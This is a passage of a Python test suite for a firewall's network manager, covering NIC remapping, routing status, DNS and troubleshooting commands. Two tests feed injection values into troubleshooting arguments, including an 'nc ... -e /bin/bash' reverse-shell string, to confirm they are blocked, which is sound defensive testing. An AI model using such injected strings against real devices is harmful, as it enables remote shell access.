            dnsmasq_max_lease_setting = subprocess.check_output("grep dhcp-lease-max= /etc/dnsmasq.conf", shell=True).decode('utf-8').split('=')
            print(f"{value} vs {dnsmasq_max_lease_setting[1]}")
            assert int(dnsmasq_max_lease_setting[1]) == value, "dnsmasq value matched"

    def test_400_nic_remapping(self):
        """
        Remap nics
        """
        # Get list of candidate devices to use for swapping
        device_candidates = []
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface.get("isVirtualInterface") or \
                interface.get("isVlanInterface") or \
                interface.get("isWirelessInterface"):
                # Don't consider virtual, vlan, or wireless interfaces
                continue
            device_candidates.append(interface.get("physicalDev"))

        if len(device_candidates) < 4:
            raise unittest.SkipTest("not enough devices to safely swap")

        print(device_candidates[-2:])

        # Build current device/mac mapping
        original_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
        print(f"original_device_mac_mapping={original_device_mac_mapping}")

        # Set settings forces sync-settngs call
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        remap_nics(device_candidates, original_device_mac_mapping)

    def test_401_nic_remapping_disabled_interface(self):
        """
        Remap nics with one interface disabled
        """
        # Get list of candidate devices to use for swapping
        device_candidates = []
        interface_disable_candidate = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface.get("isVirtualInterface") or \
                interface.get("isVlanInterface") or \
                interface.get("isWan") or \
                interface.get("isWirelessInterface"):
                # Don't consider virtual, vlan, or wireless interfaces
                continue
            device_candidates.append(interface.get("physicalDev"))
            if interface_disable_candidate is None:
                interface_disable_candidate = interface

        if len(device_candidates) < 4:
            raise unittest.SkipTest("not enough devices to safely swap")

        print(device_candidates[-2:])

        # disable first candidate
        interface_disable_candidate['configType'] = "DISABLED"

        # Build current device/mac mapping
        original_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
        print(f"original_device_mac_mapping={original_device_mac_mapping}")

        # Set settings forces sync-settngs call
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        remap_nics(device_candidates, original_device_mac_mapping)

    def test_402_nic_remapping_udev(self):
        """
        Remap nics using alternate udev method
        """
        # Get list of candidate devices to use for swapping
        device_candidates = []
        interface_disable_candidate = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface.get("isVirtualInterface") or \
                interface.get("isVlanInterface") or \
                interface.get("isWirelessInterface"):
                # Don't consider virtual, vlan, or wireless interfaces
                continue
            device_candidates.append(interface.get("physicalDev"))
            if interface_disable_candidate is None:
                interface_disable_candidate = interface

        if len(device_candidates) < 4:
            raise unittest.SkipTest("not enough devices to safely swap")

        print(device_candidates[-2:])

        # Build current device/mac mapping
        original_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
        print(f"original_device_mac_mapping={original_device_mac_mapping}")

        # Set settings forces sync-settngs call
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        udev_rules_filename="/etc/udev/rules.d/70-persistent-net.rules"
        with open(udev_rules_filename, "w") as file:
            for device in original_device_mac_mapping:
                file.write(f"SUBSYSTEM==\"net\", ACTION==\"add\", DRIVERS==\"?*\", ATTR{{address}}==\"{original_device_mac_mapping[device]}\", ATTR{{dev_id}}==\"0x0\", ATTR{{type}}==\"1\", KERNEL==\"eth*\", NAME=\"{device}\"\n")

        # Remove the systemd mapping files; we don't want a rename to occur
        systemd_network_path="/etc/systemd/network"
        for filename in os.listdir(systemd_network_path):
            if filename.endswith(".link"):
                os.remove(f"{systemd_network_path}/{filename}")

        # Simulate a system reboot:
        # 1. Swap last two devices with interface mapper
        command=f"/usr/share/untangle/bin/interface-mapping.sh -r {device_candidates[-1]}={device_candidates[-2]}"
        print(command)
        print(subprocess.call(command, shell=True))

        # 2. Gather this modified system mapping, simulating reboot with kernel picking different mac addresses
        modified_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
        print(f"modified_device_mac_mapping={modified_device_mac_mapping}")

        # 3. Restart networking
        command="ifdown -a -v --exclude=lo && ifup -a -v --exclude=lo && /usr/bin/systemctl-wait"
        print(command)
        print(subprocess.call(command, shell=True, stderr=subprocess.STDOUT, stdout=subprocess.DEVNULL))

        # Verify original mapping is NOT preserved
        new_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
        print(f"     new_device_mac_mapping={new_device_mac_mapping}")
        for device in original_device_mac_mapping.keys():
            assert new_device_mac_mapping[device] != original_device_mac_mapping[device], f"{device}: orig and new mac address NOT same"

        # Add the flag and try again
        udev_flag_filename="/usr/share/untangle/conf/interface-mapping-use-udev"
        Path(udev_flag_filename).touch()

        # 4. Restart networking
        command="ifdown -a -v --exclude=lo && ifup -a -v --exclude=lo && /usr/bin/systemctl-wait"
        print(command)
        print(subprocess.call(command, shell=True, stderr=subprocess.STDOUT, stdout=subprocess.DEVNULL))

        # Verify original mapping is preserved
        new_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
        print(f"     new_device_mac_mapping={new_device_mac_mapping}")
        for device in original_device_mac_mapping.keys():
            assert new_device_mac_mapping[device] == original_device_mac_mapping[device], f"{device}: orig and new mac address same"

        os.remove(udev_rules_filename)
        os.remove(udev_flag_filename)

    def test_500_status_interface_transfer(self):
        """
        Status, interface transfer fields
        """
        first_symbolic_device = global_functions.uvmContext.networkManager().getNetworkSettings()["interfaces"]["list"][0]["symbolicDev"]
        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('INTERFACE_TRANSFER', first_symbolic_device)
        except:
            assert False, "could not run command"

        print(f"status={status}")

        # Should be non-empty string with space separated values
        assert status is not None and len(status.split(" ")), "contains status fields"

    def test_501_status_interface_ip_address(self):
        """
        Status, interface IP address fields
        """
        first_symbolic_device = global_functions.uvmContext.networkManager().getNetworkSettings()["interfaces"]["list"][0]["symbolicDev"]
        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('INTERFACE_IP_ADDRESSES', first_symbolic_device)
        except:
            assert False, "could not run command"

        print(f"status={status}")

        # Should be non-empty string with space separated values
        assert status is not None and len(status.split(" ")), "contains status fields"

    def test_502_status_interface_arp_table(self):
        """
        Status, interface arp fields
        """
        first_symbolic_device = global_functions.uvmContext.networkManager().getNetworkSettings()["interfaces"]["list"][0]["symbolicDev"]
        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('INTERFACE_ARP_TABLE', first_symbolic_device)
        except:
            assert False, "could not run command"

        print(f"status={status}")

        # Should be non-empty string with space separated values
        # Should always be at least one ARP address
        assert status is not None and len(status.split(" ")), "contains status fields"

    def test_503_status_dynamic_routing(self):
        """
        Status, dynamic routing

        Does not actually need to be connected to verify status
        """
        network_settings = global_functions.uvmContext.networkManager().getNetworkSettings()

        # Get WAN/LAN addresses
        wan_address = None
        wan_network = None
        wan_prefix = 24
        lan_network = None
        lan_prefix = 24
        for interface in network_settings["interfaces"]["list"]:
            if interface.get("isWan") is True:
                if wan_address is not None:
                    continue
                print("WAN interface status=")
                status = global_functions.uvmContext.networkManager().getInterfaceStatus(interface.get("interfaceId"))
                print(status)
                wan_address = status["v4Address"]
                # v4MaskedAddress is "<ip>/<prefix>" for normal networks, but a bare IP when prefix is /32
                # (PPPoE point-to-point WAN) — see IPMaskedAddress.toString(). It can also be None when
                # v4PrefixLength is unset. Use the separate v4PrefixLength field instead of parsing.
                masked = status.get("v4MaskedAddress")
                if masked and "/" in masked:
                    (wan_network, wan_prefix) = masked.split("/")
                else:
                    wan_network = masked or wan_address
                    wan_prefix = status.get("v4PrefixLength") or 32
            else:
                if lan_network is None:
                    print("LAN interface status=")
                    status = global_functions.uvmContext.networkManager().getInterfaceStatus(interface.get("interfaceId"))
                    print(status)
                    masked = status.get("v4MaskedAddress")
                    if masked and "/" in masked:
                        (lan_network, lan_prefix) = masked.split("/")
                    else:
                        lan_network = masked or status.get("v4Address")
                        lan_prefix = status.get("v4PrefixLength") or 24

        network_settings = global_functions.uvmContext.networkManager().getNetworkSettings()
        network_settings["dynamicRoutingSettings"]["enabled"] = True
        network_settings["dynamicRoutingSettings"]["bgpEnabled"] = True
        network_settings["dynamicRoutingSettings"]["bgpRouterAs"] = "12345"
        network_settings["dynamicRoutingSettings"]["bgpRouterId"] = wan_address
        network_settings["dynamicRoutingSettings"]["bgpNetworks"]["list"] = [{
            "area": 0,
            "description": "local",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DynamicRouteNetwork",
            "network": lan_network,
            "prefix": lan_prefix,
            "ruleId": 1
        }]
        network_settings["dynamicRoutingSettings"]["ospfEnabled"] = True
        network_settings["dynamicRoutingSettings"]["ospfNetworks"]["list"] = [{
            "area": 1,
            "description": "net",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DynamicRouteNetwork",
            "network": wan_network,
            "prefix": wan_prefix,
            "ruleId": 1
        }]
        global_functions.uvmContext.networkManager().setNetworkSettings(network_settings)

        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('DYNAMIC_ROUTING_TABLE', None)
        except:
            assert False, "could not run command"

        print(f"route_status={status}")
        # Empty string is fine
        assert status is not None, "dynamic route table is not None"

        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('DYNAMIC_ROUTING_BGP', None)
        except:
            assert False, "could not run command"

        print(f"bgp_status={status}")
        # Earlier versions had an error for sed
        assert "sed:" not in status, "dynamic bgp does not contain sed error"
        # BGP should contain something
        assert status is not None and len(status.split(" ")), "dynamic bgp contains status fields"

        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('DYNAMIC_ROUTING_OSPF', None)
        except:
            assert False, "could not run command"

        print(f"ospf_status={status}")
        # Earlier versions had an error for sed
        assert "sed:" not in status, "dynamic ospf does not contain sed error"
        # Empty string is fine
        assert status is not None, "dynamic route ospf is not None"



    def test_577_bgp_dynamic_routing(self):
        """
        This tests adds remote NGFW as a BGP neighbor
        If successfully connected, the local NGFW's BGP neighbor should show as RemoteNGFW ip address
        """

        if runtests.quick_tests_only:
            raise unittest.SkipTest('Skipping a time consuming test')
        bgp_remote = subprocess.call(["ping","-W","5","-c","1",BGP_REMOTE["serverAddress"]],stdout=subprocess.PIPE,stderr=subprocess.PIPE)
        bgp_local = subprocess.call(["ping","-W","5","-c","1",BGP_LOCAL["serverAddress"]],stdout=subprocess.PIPE,stderr=subprocess.PIPE)
        if (bgp_remote !=0):
            raise unittest.SkipTest("Remote BGP NGFW Unreachable")
        if (bgp_local !=0):
            raise unittest.SkipTest("Local BGP NGFW Unreachable")
        remote_uvm_context = Uvm().getUvmContext(timeout=240, scheme="https", hostname=BGP_REMOTE["serverAddress"], username="admin", password=BGP_REMOTE["adminPassword"])
        remote_uid = remote_uvm_context.getServerUID()
        local_uid = global_functions.uvmContext.getServerUID()
        assert(remote_uid != local_uid)
        network_settings = global_functions.uvmContext.networkManager().getNetworkSettings()
        remote_network_settings = remote_uvm_context.networkManager().getNetworkSettings()

        network_settings = global_functions.uvmContext.networkManager().getNetworkSettings()
        network_settings["dynamicRoutingSettings"]["enabled"] = True
        network_settings["dynamicRoutingSettings"]["bgpEnabled"] = True
        network_settings["dynamicRoutingSettings"]["bgpRouterAs"] = "3456"
        network_settings["dynamicRoutingSettings"]["bgpRouterId"] = "99.99.99.99"
        network_settings["dynamicRoutingSettings"]["bgpNetworks"]["list"] = [{
            "area": 0,
            "description": "local",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DynamicRouteNetwork",
            "network": BGP_REMOTE["networks"],
            "prefix": BGP_REMOTE["lan_prefix"],
            "ruleId": 1
        }]
        network_settings["dynamicRoutingSettings"]["bgpNeighbors"]["list"] = [{
            "as": "6543",
            "description": "remote",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DynamicRouteBgpNeighbor",
            "ipAddress": BGP_REMOTE["serverAddress"],
            "ruleId": 1
        }]
        global_functions.uvmContext.networkManager().setNetworkSettings(network_settings)

        remote_network_settings = remote_uvm_context.networkManager().getNetworkSettings()
        orig_remote_network_settings = copy.deepcopy(remote_network_settings)
        remote_network_settings["dynamicRoutingSettings"]["enabled"] = True
        remote_network_settings["dynamicRoutingSettings"]["bgpEnabled"] = True
        remote_network_settings["dynamicRoutingSettings"]["bgpRouterAs"] = "6543"
        remote_network_settings["dynamicRoutingSettings"]["bgpRouterId"] = "88.88.88.88"
        remote_network_settings["dynamicRoutingSettings"]["bgpNetworks"]["list"] = [{
            "area": 0,
            "description": "local",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DynamicRouteNetwork",
            "network": BGP_LOCAL["networks"],
            "prefix": BGP_LOCAL["lan_prefix"],
            "ruleId": 1
        }]
        remote_network_settings["dynamicRoutingSettings"]["bgpNeighbors"]["list"] = [{
            "as": "3456",
            "description": "remote",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DynamicRouteBgpNeighbor",
            "ipAddress": BGP_LOCAL["serverAddress"],
            "ruleId": 1
        }]
        remote_uvm_context.networkManager().setNetworkSettings(remote_network_settings)

        time.sleep(10)
        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('DYNAMIC_ROUTING_BGP', None)
        except:
            assert False, "could not run command"
        assert( BGP_REMOTE['serverAddress'] in status)
        print(f"bgp_status={status}")
        
        remote_uvm_context.networkManager().setNetworkSettings(orig_remote_network_settings)


    def test_504_status_routing_table(self):
        """
        Status, current route table
        """
        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('ROUTING_TABLE', None)
        except:
            assert False, "could not run command"

        print(f"status={status}")

        # Route table should minimally have default routes in any configuration
        assert "default via" in status, "route table contains default routes"

    def test_505_status_qos(self):
        """
        Status, QOS
        """
        network_settings = global_functions.uvmContext.networkManager().getNetworkSettings()
        network_settings["qosSettings"]["qosEnabled"] = True
        global_functions.uvmContext.networkManager().setNetworkSettings(network_settings)

        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('QOS', None)
        except:
            assert False, "could not run command"

        status = status.replace("\'", "\"")
        status = json.loads(status)

        print(len(status))
        print(f"status={status}")

        # QOS is an array of objects
        assert len(status) > 0, "qos status non empty"

    def test_506_status_dhcp_leases(self):
        """
        Status, DHCP leases
        """
        status = None
        try:
            status = global_functions.uvmContext.networkManager().getStatus('DHCP_LEASES', None)
        except:
            assert False, "could not run command"

        print(f"status={status}")

        # This can be an empty string
        assert status is not None, "dhcp status is not None"

    def test_600_troubleshooting_connectivity(self):
        """
        Troubleshooting, connectivity
        """
        output = get_troubleshooting_output(command='CONNECTIVITY',arguments={
                "DNS_TEST_HOST": "updates.edge.arista.com", 
                "TCP_TEST_HOST": "updates.edge.arista.com"
            })

        # Don't care about success/failure just that we see the test ran
        assert "Testing DNS" in output, "dns test"
        assert "Testing TCP Connectivity" in output, "tcp connectivity test"

    def test_601_troubleshooting_reachable(self):
        """
        Troubleshooting, reachable
        """
        output = get_troubleshooting_output(command='REACHABLE',arguments={
                "HOST": "8.8.8.8"
            })

        # Don't care about success/failure just that we see the test ran
        assert "ping statistics" in output, "reachable test"

    def test_602_troubleshooting_dns(self):
        """
        Troubleshooting, DNS lookup
        """
        output = get_troubleshooting_output(command='DNS',arguments={
                "HOST": "www.google.com"
            })

        # Don't care about success/failure just that we see the test ran
        assert "has address" in output, "dns test"

    def test_603_troubleshooting_connection(self):
        """
        Troubleshooting, connection
        """
        output = get_troubleshooting_output(command='CONNECTION',arguments={
                "HOST": "www.google.com",
                "HOST_PORT": "80"
            })

        # Don't care about success/failure just that we see the test ran
        assert "(http) open" in output, "connection test"

    def test_604_troubleshooting_path(self):
        """
        Troubleshooting, path.
        """
        output = get_troubleshooting_output(command='PATH',arguments={
                "HOST": "www.google.com",
                "PROTOCOL": "I"
            })

        # Don't care about success/failure just that we see the test ran
        assert "traceroute to" in output, "path test"

    def test_605_troubleshooting_download(self):
        """
        Troublewshooting, download
        """
        output = get_troubleshooting_output(command='DOWNLOAD',arguments={
                "URL": "http://cachefly.cachefly.net/5mb.test"
            })

        # Don't care about success/failure just that we see the test ran
        assert "saved" in output, "dns test"


    def test_607_troubleshooting_connection_reverse_shell(self):
        """
        Test should pass ONLY if get_troubleshooting_output returns specific failure output for an invalid entry.
        """
        output = get_troubleshooting_output(command='CONNECTION', arguments={
            "HOST": "-e /bin/bash www.google.com",
            "HOST_PORT": "80"
        })

        assert output == "runTroubleshooting returned None (likely blocked or errored)", \
            "Expected get_troubleshooting_output to fail, but it succeeded"

    def test_701_remove_dpkg_files(self):
        """
        Removing dpkg files
        """
        dpkg_file_name = '740-test.dpkg-old'
        dir_path = '/etc/untangle/'
        search_string = '*.dpkg-*'
        dir_list = [os.path.abspath(dir.path)+ '/' for dir in os.scandir(dir_path) if dir.is_dir()]
        # listing directories under /etc/untangle/ and
        # creating files with .dkpg- extension
        for dir in dir_list:
           with open(dir + dpkg_file_name, "w") as f:
              f.write("residual file test")

        #.dkpg- extension files are present
        residual_files = find_files(dir_path, search_string)
        assert len(residual_files) > 0

        # Set settings forces sync-settings call
        # Restore original settings to return to initial settings
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
        #sync settings should cleanup .dkpg- extension files
        residual_files = find_files(dir_path, search_string)
        assert len(residual_files) == 0

    def test_702_remove_snort_files(self):
        """
        Removing snort files
        """
        snort_file_name = '740-snort'
        dir_path = '/etc/untangle/iptables-rules.d/'
        search_string = '*-snort*'
        # creating files with *-snort* extension
        with open(dir_path + snort_file_name, "w") as f:
            f.write("snort file test")

        #*-snort* extension files are present
        snort_files = find_files(dir_path, search_string)
        print(snort_files)
        assert len(snort_files) > 0
        # Set settings forces sync-settings call
        # Restore original settings to return to initial settings
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
        #sync settings should cleanup *-snort* extension files
        snort_files = find_files(dir_path, search_string)
        assert len(snort_files) == 0
    
    def test_012_remove_unreachable_host(self):
        """
        Remove unreachable host
        """
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        interfaces = netsettings['interfaces']['list']
        assert (len(interfaces) > 0)
        # Get the first interface name from the settings
        interface_name = interfaces[0]["systemDev"]
        
        # Backup original configuration file and set a new file with updated configuration
        untangle_vm_conf_filename = "/usr/share/untangle/conf/untangle-vm.conf"
        untangle_vm_conf_tmp_filename = f"{untangle_vm_conf_filename}.tmp"
        untangle_vm_conf_original_filename = f"{untangle_vm_conf_filename}.orig"

        shutil.copyfile(untangle_vm_conf_filename, untangle_vm_conf_original_filename)

        host_cleaner_interval = 5000
        host_cleaner_max_unreachable = 60000
        vm_conf = []
        with open(untangle_vm_conf_filename, "r") as file:
            for line in file:
                if line.startswith("host_cleaner_interval="):
                    line = f"host_cleaner_interval=\"{str(host_cleaner_interval)}\"\n"
                if line.startswith("host_cleaner_max_unreachable="):
                    line = f"host_cleaner_max_unreachable=\"{str(host_cleaner_max_unreachable)}\"\n"
                vm_conf.append(line)
            file.close()

        with open(untangle_vm_conf_tmp_filename, "w") as file:
            for line in vm_conf:
                file.write(line)
            file.close()

        os.replace(untangle_vm_conf_tmp_filename, untangle_vm_conf_filename)
        ## Restart uvm
        global_functions.uvmContext = global_functions.restart_uvm()

        # Add a host entry which is not part of the network
        unreachable_entry = {}
        unreachable_entry['usernameDirectoryConnector'] = 'unrechable_host'
        ip_address = global_functions.get_broadcast_address(interface_name)
        #Cover the PPPOE case where broadcast address is recieved as x.x.x.x/xx instead of x.x.x.x
        if "/" in ip_address and ip_address.split("/")[1].isdigit():
        #Broadcast address of pppoe interface is reachable,  modifying last ip segment to 255
            unreachable_entry['address'] = ".".join(ip_address.split("/")[0].split(".")[:-1] + ["255"])
        else:
            unreachable_entry['address'] = ip_address

        global_functions.uvmContext.hostTable().setHostTableEntry( unreachable_entry['address'], unreachable_entry )

        client_entry = {}
        client_entry['address'] = remote_control.client_ip
        client_entry['usernameDirectoryConnector'] = remote_control.run_command("hostname -s", stdout=True)
        global_functions.uvmContext.hostTable().setHostTableEntry( client_entry['address'], client_entry )
        
        # Let the cleanup thread remove the unreachable host
        time.sleep(90)

        # Try to retrieve the host entry
        unreachable_entry = global_functions.uvmContext.hostTable().getHostTableEntry( unreachable_entry['address'] )
        client_entry = global_functions.uvmContext.hostTable().getHostTableEntry( client_entry['address'] )

        ##
        ## Restore orginal untangle-vm.conf
        shutil.copyfile(untangle_vm_conf_original_filename, untangle_vm_conf_filename)
        global_functions.uvmContext = global_functions.restart_uvm()

        assert (unreachable_entry == None)
        assert (client_entry != None)

        # Cleanup
        global_functions.uvmContext.hostTable().removeHostTableEntry( client_entry['address'] )

    def test_705_mac_address_vendor_lookup_list(self):
        """
        Verify we can get vendors for the mac addresses
        """
        deviceStatus = global_functions.uvmContext.networkManager().getDeviceStatus()
        interfaceList = deviceStatus["list"]
        if(len(interfaceList) <= 0): 
            raise unittest.SkipTest('Interface Not Known')
        if(interfaceList[0]["macAddress"] == None):
            raise unittest.SkipTest('MAC Address Not Known')
        mac_address_list = { 'javaClass': 'java.util.LinkedList', 'list': [interfaceList[0]["macAddress"]] }

        # Get vendor for mac Address
        mac_address_vendor_map = global_functions.uvmContext.networkManager().lookupMacVendorList(mac_address_list)
        assert(len(mac_address_vendor_map) > 0)

    def test_706_lookup_vendor_for_mac_address_list(self):
        """
        Verify we can get vendors for the mac addresses.
        """
        # MAC address list in string format
        mac_address_list_string = "f0:35:75:af:2e:72,84:47:09:02:41:e6,00:23:81:52:e4:1e,5c:61:99:42:44:5e,48:25:67:01:e4:e9"

        mac_address_vendor_map = global_functions.uvmContext.deviceTable().lookupMacVendor(mac_address_list_string)

        # Check if result is None
        self.assertIsNotNone(mac_address_vendor_map, "The result should not be None.")
        self.assertIsInstance(mac_address_vendor_map, list, "The result should be a list.")

        # Verify the output contains expected fields
        for entry in mac_address_vendor_map:
            self.assertIsInstance(entry, dict, "Each entry should be a dictionary.")
            self.assertIn('MAC', entry, "Each entry should contain 'MAC'.")
            self.assertIn('Organization', entry, "Each entry should contain 'Organization'.")

    def test_707_lookup_vendor_for_single_mac_address(self):
        """
        Verify we can get the vendor for a single MAC address.
        """
        # Single MAC address
        mac_address_string = "f0:35:75:af:2e:72"

        mac_address_vendor_map = global_functions.uvmContext.deviceTable().lookupMacVendor(mac_address_string)

        # Check if result is None
        self.assertIsNotNone(mac_address_vendor_map, "The result should not be None.")
        self.assertIsInstance(mac_address_vendor_map, list, "The result should be a list.")

        # Check that the list has exactly one entry
        self.assertEqual(len(mac_address_vendor_map), 1, "The result should contain exactly one entry.")

        # Verify the single entry in the list contains the expected fields
        entry = mac_address_vendor_map[0]
        self.assertIsInstance(entry, dict, "The entry should be a dictionary.")
        self.assertIn('MAC', entry, "The entry should contain 'MAC'.")
        self.assertIn('Organization', entry, "The entry should contain 'Organization'.")

    def test_708_lookup_vendor_for_empty_mac_address(self):
        """
        Verify behavior for an empty MAC address.
        """
        # Empty MAC address
        empty_mac_address = ""

        mac_address_vendor_map = global_functions.uvmContext.deviceTable().lookupMacVendor(empty_mac_address)

        # Check if result is None
        self.assertIsNone(mac_address_vendor_map, "The result should be None for an empty MAC address.")
    
    def test_709_lookup_vendor_for_null_mac_address(self):
        """
        Verify behavior for a null MAC address.
        """
        # Null MAC address
        null_mac_address = None

        mac_address_vendor_map = global_functions.uvmContext.deviceTable().lookupMacVendor(null_mac_address)

        # Check if result is None
        self.assertIsNone(mac_address_vendor_map, "The result should be None for a null MAC address.")

    def test_710_lookup_vendor_for_invalid_mac_address(self):
        """
        Verify behavior for an invalid MAC address.
        """
        # Invalid MAC address
        invalid_mac_address = "0:1A:B:3C:"

        mac_address_vendor_map = global_functions.uvmContext.deviceTable().lookupMacVendor(invalid_mac_address)

        # Check if the result contains an 'Organization' field with value 'Unknown'
        self.assertEqual(mac_address_vendor_map, [{'Organization': 'Unknown', 'MAC': '0:1A:B:3C:'}],
                        "The result should have an 'Organization' field with value 'Unknown' for an invalid MAC address.")

    def test_720_dnsmasq_source(self):
        """
        Verify that DNS resolver addresses are properly "pinned" to their interfaces
        """
        tcpdump_timeout = 5

        # Public DNS resolvers from https://www.lifewire.com/free-and-public-dns-servers-2626062
        public_dns_resolvers = ["8.8.8.8", "8.8.4.4", "9.9.9.9", "149.112.112.112"]
        dns_addresses = ["www.google.com", "www.microsoft.com", "www.apple.com", "www.facebook.com"]
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()

        # Get enabled WAN interfaces, static, Ethernet
        wan_interfaces = []
        for interface in netsettings["interfaces"]["list"]:
            if interface["isWan"] is not True:
                continue
            if interface.get("configType") == 'DISABLED':
                continue
            if interface.get("v4ConfigType") != 'STATIC':
                continue
            if interface["v4ConfigType"] == "PPPOE":
                continue
            wan_interfaces.append(interface)

        # Don't continue if we have too little, too many interfaces
        if len(wan_interfaces) < 2:
            raise unittest.SkipTest("less than 2 WAN interfaces found")

        if len(wan_interfaces) > len(public_dns_resolvers):
            raise unittest.SkipTest("more WAN interfaces than defined DNS resolvers")

        # Update DNS resolvers from public list
        # maintain map of symbolic dev and the associated public DNS resolver
        dev_resolver_map = {}
        public_dns_resolver_index = 0
        for wan_interface in wan_interfaces:
            wan_interface["v4StaticDns1"] = public_dns_resolvers[public_dns_resolver_index]
            wan_interface["v4StaticDns2"] = ""
            dev_resolver_map[wan_interface["symbolicDev"]] = public_dns_resolvers[public_dns_resolver_index]
            public_dns_resolver_index += 1
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)
        print(dev_resolver_map)

        # Creae a forked timeout process to run tcpdump on DNS port.
        output_file_name = f"/tmp/{self.__class__.__name__}_{sys._getframe().f_code.co_name}"
        command=f"rm -f {output_file_name} ; timeout {tcpdump_timeout}s tcpdump -i any -n --direction out port 53 > {output_file_name} &"
        print(f"command={command}")
        subprocess.call(command, shell=True, stderr=sys.stdout.buffer)

        # Perform lookups from client
        for dns_address in dns_addresses:
            remote_control.run_command(f"dig {dns_address}")

        # The lookups will be quick so just do a full wait for the forked process to complete
        time.sleep(tcpdump_timeout)

        # Read tcpdump
        with open(output_file_name, "r") as f:
            lines = f.readlines()
            f.close()

        invalid_dns = False
        # Analyze tcpdump for our WAN interfaces to verify DNS resolvers are going where we expect.
        # In the following example, expecting eth2 to be using 8.8.8.8.
        # 12:25:24.719264 eth2  Out IP arista.domain.com.4028 > 8.8.8.8.domain: 60147+ [1au] A? www.notlikely.com. (58)
        tcpdump_match_re = re.compile('^[^\s]+\s+([^\s]+)\s+Out\s+IP\s+([^\s]+)\s+>\s+([^\:]+).+')
        for line in lines:
            matches = tcpdump_match_re.match(line)
            if matches is not None:
                dev = matches.group(1)
                resolver = matches.group(3)
                resolver = resolver[0:resolver.rfind(".")]
                if dev in dev_resolver_map:
                    print(f"dev={dev}, resolver={resolver}")
                    if dev_resolver_map[dev] != resolver:
                        print(f"found incorrect dns resolver on device")
                        invalid_dns = True

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
        assert invalid_dns is False, "dns resolvers properly pinned to devices"


    def test_800_troubleshooting_trace(self):
        """
        Troubleshooting, trace
        """
        interface = global_functions.uvmContext.networkManager().getNetworkSettings()["interfaces"]["list"][0]["symbolicDev"]

        output = get_troubleshooting_output(command='TRACE',arguments={
                "TIMEOUT": "10",
                "MODE": "BASIC",
                "HOST": "any",
                "INTERFACE": interface,
                "FILENAME": "test.pcap"
            })

        # Don't care about success/failure just that we see the test ran
        assert "tcpdump:" in output, "trace test"

    def test_801_runtroubleshoot_argument_exploit_test(self):
        """
        Verify argument exploit is not possible in runTroubleshooting functionality
        """
        # runTroubleshooting using arguments matching suspicious characters
        with pytest.raises(JSONRPCException) as error:
            global_functions.uvmContext.networkManager().runTroubleshooting(
                "DNS", { "HOST": "1&nc 192.168.56.129:3333 -e /bin/bash" }
            )
        assert "Invalid arguments for troubleshooting command DNS" in troubleshooting_rpc_error_text(error.value)

        # runTroubleshooting using valid arguments
        execResult = global_functions.uvmContext.networkManager().runTroubleshooting("DNS", { "HOST": "amazon.com" })
        time.sleep(3)
        assert(execResult.getResult() == 0)

    def test_740_arp_updates_over_wan(self):
        """
        Verify ARP updates cron script is executing for all active WANs
        """
        cron_script = '/etc/cron.hourly/arp-updates-cron'

        # Enable sending ARP updates network settings
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['sendUnsolicitedArpUpdates'] = True
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        try:
            result = subprocess.run(
                [cron_script],
                check=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
        except subprocess.CalledProcessError as e:
            print(f"Cron script {cron_script} failed: {e.stderr.strip()}")
            assert False, f"could not run cron script {cron_script}"

        # Get WAN tuple
        index_of_wans = global_functions.get_wan_tuples()
        output = result.stdout

        missing_ips = []
        for wan in index_of_wans:
            # Check if script output contains ARP update entry
            if f"ARPING {wan[1]} from {wan[1]}" not in output:
                missing_ips.append(wan[1])

        if missing_ips:
            print(f"Missing replies from: {', '.join(missing_ips)}")
            assert(False)
        else:
            assert(True)
    def test_802_runts_CONNECTIVITY_DNS_TEST_HOST_exploit(self):
        """
        Verify CONNECTIVITY command blocks exploit attempts in DNS_TEST_HOST argument.
        """
        args = {
            "DNS_TEST_HOST": "updates.edge.arista.com",
            "TCP_TEST_HOST": "updates.edge.arista.com"
        }
        run_exploit_test("CONNECTIVITY", args, "DNS_TEST_HOST")

    def test_803_runts_CONNECTIVITY_TCP_TEST_HOST_exploit(self):
        """
        Verify CONNECTIVITY command blocks exploit attempts in TCP_TEST_HOST argument.
        """
        args = {
            "DNS_TEST_HOST": "updates.edge.arista.com",
            "TCP_TEST_HOST": "updates.edge.arista.com"
        }
        run_exploit_test("CONNECTIVITY", args, "TCP_TEST_HOST")

